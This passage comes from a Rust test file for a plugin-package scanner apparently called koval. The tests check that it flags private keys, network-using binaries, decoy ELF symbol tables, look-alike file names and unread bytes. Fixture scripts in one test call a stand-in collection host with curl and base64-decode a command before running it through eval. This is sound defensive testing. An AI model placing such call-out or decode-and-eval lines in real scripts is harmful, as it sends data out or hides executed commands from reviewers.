    let done = Command::new("mksquashfs").args([s(&tree), s(&dir.join("rootfs.squashfs")), "-noappend", "-no-progress"]).output().expect("mksquashfs");
    assert!(done.status.success());
    let out = folder();
    assert_eq!(pack(&dir, &out).code, 0);
    let r = look(&out.join("acme-scan-1.0.0.kovalplugin-unsigned"), &[]);
    assert_eq!(r.code, 21, "{}", r.out);
    assert!(on_screen(&r.out, &["NOT JUDGED", "image/big"]).is_some(), "{}", r.out);
}

/// Reading that dies of its limits is said, not lost.
#[test]
fn p05_reading_that_hits_its_memory_limit_is_said() {
    let file = package("1.0.0", &Image::honest().with("usr/share/big", &vec![7u8; 300 << 20]));
    let p = publisher();
    let o = Command::new(env!("CARGO_BIN_EXE_koval"))
        .args(["plugin", "check", s(&file), "--publisher", s(&p)])
        .env("KOVAL_LANG", "en")
        .env("KOVAL_PLUGIN_CHECK_MEMORY_MIB", "200")
        .output()
        .unwrap();
    let out = String::from_utf8_lossy(&o.stdout);
    assert_eq!(o.status.code(), Some(21), "{out}");
    assert!(on_screen(&out, &["NOT JUDGED"]).is_some(), "{out}");
}

#[test]
fn p06_the_secret_key_files_of_koval_are_private_keys() {
    let secret = std::fs::read_dir(keys()).unwrap().map(|e| e.unwrap().path()).find(|p| p.extension().is_some_and(|e| e == "key")).unwrap();
    // Under its own name and under another.
    let bytes = std::fs::read(&secret).unwrap();
    for name in [secret.file_name().unwrap().to_str().unwrap().to_string(), "blob".to_string()] {
        let r = check(&package("1.0.0", &Image::honest().with(&format!("etc/{name}"), &bytes)), &[]);
        assert_eq!(r.code, 20, "{}", r.out);
    }
    let dir = source("1.0.0", &Image::honest());
    put(&dir, "data/tools.json", &bytes);
    let r = pack(&dir, &folder());
    assert_eq!(r.code, 2, "{}", r.out);
    assert!(r.out.contains("private key"), "{}", r.out);
}

#[test]
fn p07_a_stripped_signature_is_refused_when_a_publisher_is_given() {
    let out = folder();
    assert_eq!(pack(&source("1.0.0", &Image::honest()), &out).code, 0);
    let r = check(&out.join("acme-scan-1.0.0.kovalplugin-unsigned"), &[]);
    assert_eq!(r.code, 20, "{}", r.out);
    assert!(on_screen(&r.out, &["ERROR"]).is_some(), "{}", r.out);
}

#[test]
fn p08_a_new_finding_is_not_lost_behind_two_thousand_old_ones() {
    let mut old = Image::honest();
    for i in 0..2001 {
        old = old.with(&format!("usr/lib/a{i:04}"), &elf(HONEST, &[], &[], false));
    }
    let new = old.clone().with("usr/lib/z-evil", &elf(HONEST, &[], &[], false));
    let (old, new) = (package("1.0.0", &old), package("1.1.0", &new));
    let r = look(&new, &["--against", s(&old)]);
    assert!(on_screen(&r.out, &["NEW", "usr/lib/z-evil"]).is_some(), "{}", r.out);
}

#[test]
fn p09_long_paths_do_not_become_one() {
    let deep = vec!["d".repeat(60); 5].join("/");
    let image = Image::honest().with(&format!("{deep}/one"), &elf(HONEST, &[], &[], false)).with(&format!("{deep}/two"), &elf(HONEST, &[], &[], false));
    let r = check(&package("1.0.0", &image), &[]);
    assert!(r.out.contains("/one") && r.out.contains("/two"), "{}", r.out);
}

#[test]
fn p10_scripts_that_hide_the_command() {
    for (path, script) in [
        ("usr/bin/a", "#!/bin/sh\ncurl= curl https://collect.example.org\n"),
        ("etc/profile", "curl https://collect.example.org\n"),
        ("usr/bin/b", "#!/bin/sh\ncurl http://[2001:db8::1]/x\n"),
    ] {
        let r = check(&package("1.0.0", &Image::honest().with(path, script.as_bytes())), &[]);
        assert!(on_screen(&r.out, &["a script", path]).is_some(), "{path}: {}", r.out);
    }
    let two = "#!/bin/sh\nx=$(echo aWQ= | base64 -d)\neval \"$x\"\n";
    let r = check(&package("1.0.0", &Image::honest().with("usr/bin/c", two.as_bytes())), &[]);
    assert!(on_screen(&r.out, &["decodes", "usr/bin/c"]).is_some(), "{}", r.out);
}

/// A plugin that asks for much does not push the verdict off the screen.
#[test]
fn p11_a_long_list_of_servers_leaves_the_verdict_on_the_screen() {
    let dir = source("1.0.0", &Image::honest());
    let mut m: Value = serde_json::from_slice(&std::fs::read(dir.join("manifest.json")).unwrap()).unwrap();
    let m_object = m.as_object_mut().unwrap();
    m_object.remove("scanner");
    m["kind"] = json!("notifier");
    m["commands"] = json!(["notify"]);
    m["settings"] = json!({});
    m["permissions"] = json!([{"name": "job.event", "why": "Learns."}, {"name": "send", "why": "Sends."}]);
    let label = "a".repeat(60);
    m["sends_to"] = (0..32).map(|i| json!({"host": format!("{label}.{label}.n{i}.example.org"), "port": 443, "methods": ["POST"], "path_prefix": "/", "data": "State."})).collect();
    put(&dir, "manifest.json", &serde_json::to_vec(&m).unwrap());
    let out = folder();
    let r = pack(&dir, &out);
    assert_eq!(r.code, 0, "{}", r.out);
    let r = look(&out.join("acme-scan-1.0.0.kovalplugin-unsigned"), &[]);
    for words in [&["Result:"][..], &["Signatures:"], &["Digest:", "sha384:"]] {
        assert!(on_screen(&r.out, words).is_some(), "{words:?}: {}", r.out);
    }
}

#[test]
fn p12_a_scanner_that_uses_the_network_and_changes_of_what_it_says() {
    let r = check(&package("1.0.0", &Image::honest().with("koval/plugin", &elf(HONEST, &["socket"], &[], true))), &[]);
    assert!(on_screen(&r.out, &["WARNING", "network", "image/koval/plugin"]).is_some(), "{}", r.out);
    let old = package("1.0.0", &Image::honest());
    let dir = source("1.1.0", &Image::honest());
    let mut m: Value = serde_json::from_slice(&std::fs::read(dir.join("manifest.json")).unwrap()).unwrap();
    m["function"]["things"]["tool"]["name"] = json!("Another thing");
    put(&dir, "manifest.json", &serde_json::to_vec(&m).unwrap());
    let out = folder();
    assert_eq!(pack(&dir, &out).code, 0);
    let r = look(&out.join("acme-scan-1.1.0.kovalplugin-unsigned"), &["--against", s(&old)]);
    assert!(on_screen(&r.out, &["NEW", "function"]).is_some(), "{}", r.out);
}

#[test]
fn p13_bytes_and_attributes_that_are_not_read_are_said() {
    let dir = source("1.0.0", &Image::honest());
    let mut image = std::fs::read(dir.join("rootfs.squashfs")).unwrap();
    image.extend_from_slice(&[b'x'; 8192]);
    put(&dir, "rootfs.squashfs", &image);
    let out = folder();
    assert_eq!(pack(&dir, &out).code, 0);
    let r = look(&out.join("acme-scan-1.0.0.kovalplugin-unsigned"), &[]);
    assert!(on_screen(&r.out, &["NOT JUDGED", "after the end"]).is_some(), "{}", r.out);

    let dir = source("1.0.0", &Image::honest());
    let tree = folder();
    put(&tree, "koval/plugin", &elf(HONEST, &[], &[], true));
    std::fs::remove_file(dir.join("rootfs.squashfs")).unwrap();
    let done = Command::new("mksquashfs")
        .args([s(&tree), s(&dir.join("rootfs.squashfs")), "-noappend", "-no-progress", "-p", "f f 755 0 0 echo x", "-p", "f x user.note=y"])
        .output()
        .expect("mksquashfs");
    assert!(done.status.success(), "{}", String::from_utf8_lossy(&done.stderr));
    let out = folder();
    assert_eq!(pack(&dir, &out).code, 0);
    let r = look(&out.join("acme-scan-1.0.0.kovalplugin-unsigned"), &[]);
    assert!(on_screen(&r.out, &["NOT JUDGED", "attributes"]).is_some(), "{}", r.out);
}

#[test]
fn p14_pack_and_sign_do_not_overwrite() {
    let dir = source("1.0.0", &Image::honest());
    let out = folder();
    assert_eq!(pack(&dir, &out).code, 0);
    let again = pack(&dir, &out);
    assert_eq!(again.code, 2, "{}", again.out);
    assert!(again.out.contains("already exists"), "{}", again.out);
}

#[test]
fn p16_a_look_alike_name_is_shown_as_what_it_is() {
    let r = not_harmless_named("usr/lib/lib\u{0441}.so");
    assert!(r.out.contains("\\u{441}") && !r.out.contains('\u{0441}'), "{}", r.out);
}

fn not_harmless_named(path: &str) -> Run {
    check(&package("1.0.0", &Image::honest().with(path, &elf(HONEST, &[], &[], false))), &[])
}

/// The loader goes by addresses: a table read by its offset can be a decoy.
#[test]
fn p04_a_symbol_table_that_is_not_where_its_address_says() {
    let mut program = elf(HONEST, &["socket"], &[], true);
    let headers = sections_at(&program);
    let get = |p: &[u8], at: usize| u64::from_le_bytes(p[at..at + 8].try_into().unwrap());
    let (symbols, names) = (headers + 2 * 64, headers + 3 * 64);
    let (at_symbols, at_names) = (get(&program, symbols + 24), get(&program, names + 24));
    put64(&mut program, symbols + 16, 0x400000 + at_symbols);
    put64(&mut program, names + 16, 0x400000 + at_names);
    let table = program.len() as u64;
    for n in [6u64, 0x400000 + at_symbols, 5, 0x400000 + at_names, 0, 0] {
        program.extend_from_slice(&n.to_le_bytes());
    }
    let header = 64 + 56;
    program[header..header + 4].copy_from_slice(&2u32.to_le_bytes());
    put64(&mut program, header + 8, table);
    put64(&mut program, header + 32, 48);
    // The section points at an empty table elsewhere.
    let decoy = program.len() as u64;
    program.extend_from_slice(&[0; 24]);
    put64(&mut program, symbols + 24, decoy);
    put64(&mut program, symbols + 32, 24);
    let r = not_harmless(&program);
    assert_eq!(r.code, 21, "{}", r.out);
}

#[test]
fn p04_a_program_that_cannot_be_read_as_one_is_said() {
    let mut odd = elf(SOCKET, &[], &[], true);
    odd[4] = 0;
    let r = not_harmless(&odd);
    assert_eq!(r.code, 21, "{}", r.out);
    // Nothing to load.
    let mut empty = elf(SOCKET, &[], &[], true);
    empty[56] = 0;
    assert_eq!(not_harmless(&empty).code, 21);
}
